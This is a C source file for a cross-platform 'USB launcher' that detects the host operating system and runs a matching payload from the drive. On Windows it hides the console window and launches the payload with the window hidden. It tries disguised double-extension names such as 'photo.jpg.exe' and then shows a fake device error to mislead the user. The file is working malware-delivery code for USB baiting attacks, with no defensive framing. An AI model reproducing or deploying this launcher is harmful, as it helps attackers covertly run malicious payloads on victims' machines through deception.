/**
 * MASTER USB LAUNCHER - Works on Windows, Linux, macOS
 * Compile separately for each OS
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <dirent.h>
#include <sys/stat.h>

#ifdef _WIN32
    #include <windows.h>
    #define SLEEP(ms) Sleep(ms)
    #define PATH_SEP "\\"
#else
    #include <unistd.h>
    #define SLEEP(ms) usleep((ms)*1000)
    #define PATH_SEP "/"
#endif

#define MAX_PATH 1024

void detect_os_and_launch() {
    char usb_path[MAX_PATH];
    char payload_path[MAX_PATH];
    
    printf("\n");
    printf("╔══════════════════════════════════╗\n");
    printf("║     USB DEVICE DETECTED          ║\n");
    printf("║     Please wait...                ║\n");
    printf("╚══════════════════════════════════╝\n");
    
    // Get USB path (where this program is running from)
    #ifdef _WIN32
        GetModuleFileName(NULL, usb_path, MAX_PATH);
        char* last_backslash = strrchr(usb_path, '\\');
        if (last_backslash) *last_backslash = '\0';
    #else
        getcwd(usb_path, MAX_PATH);
    #endif
    
    printf("[*] USB Path: %s\n", usb_path);
    
    // Determine OS and launch appropriate payload
    #ifdef _WIN32
        printf("[*] Windows system detected\n");
        snprintf(payload_path, MAX_PATH, "%s%s%s", 
                 usb_path, PATH_SEP, "windows_payload.exe");
    #elif __APPLE__
        printf("[*] macOS system detected\n");
        snprintf(payload_path, MAX_PATH, "%s%s%s", 
                 usb_path, PATH_SEP, "macos_payload.app");
    #elif __linux__
        // Check if it's Android
        if (access("/sdcard", F_OK) == 0 || access("/storage/emulated", F_OK) == 0) {
            printf("[*] Android system detected\n");
            snprintf(payload_path, MAX_PATH, "%s%s%s", 
                     usb_path, PATH_SEP, "android.apk");
        } else {
            printf("[*] Linux system detected\n");
            snprintf(payload_path, MAX_PATH, "%s%s%s", 
                     usb_path, PATH_SEP, "linux_payload.elf");
        }
    #endif
    
    // Check if payload exists
    if (access(payload_path, F_OK) == 0) {
        printf("[*] Launching payload: %s\n", payload_path);
        
        #ifdef _WIN32
            ShellExecute(NULL, "open", payload_path, NULL, NULL, SW_HIDE);
        #else
            // Fork and execute
            if (fork() == 0) {
                execl(payload_path, payload_path, NULL);
                exit(0);
            }
        #endif
        
        printf("[✓] Payload launched\n");
    } else {
        printf("[✗] Payload not found: %s\n", payload_path);
        
        // Try alternative payload names
        const char* alt_payloads[] = {
            "update.exe", "setup.exe", "installer.exe",
            "photo.jpg.exe", "document.pdf.exe",
            NULL
        };
        
        for (int i = 0; alt_payloads[i] != NULL; i++) {
            snprintf(payload_path, MAX_PATH, "%s%s%s", 
                     usb_path, PATH_SEP, alt_payloads[i]);
            if (access(payload_path, F_OK) == 0) {
                printf("[*] Found alternative: %s\n", alt_payloads[i]);
                #ifdef _WIN32
                    ShellExecute(NULL, "open", payload_path, NULL, NULL, SW_HIDE);
                #else
                    if (fork() == 0) {
                        execl(payload_path, payload_path, NULL);
                        exit(0);
                    }
                #endif
                break;
            }
        }
    }
    
    // Show fake error message
    SLEEP(2000);
    printf("\n⚠️  Error: Cannot access device. Please safely remove and reinsert.\n");
}

int main(int argc, char* argv[]) {
    // Hide console on Windows
    #ifdef _WIN32
        HWND hWnd = GetConsoleWindow();
        ShowWindow(hWnd, SW_HIDE);
    #endif
    
    detect_os_and_launch();
    
    // Keep running briefly
    SLEEP(5000);
    
    return 0;
}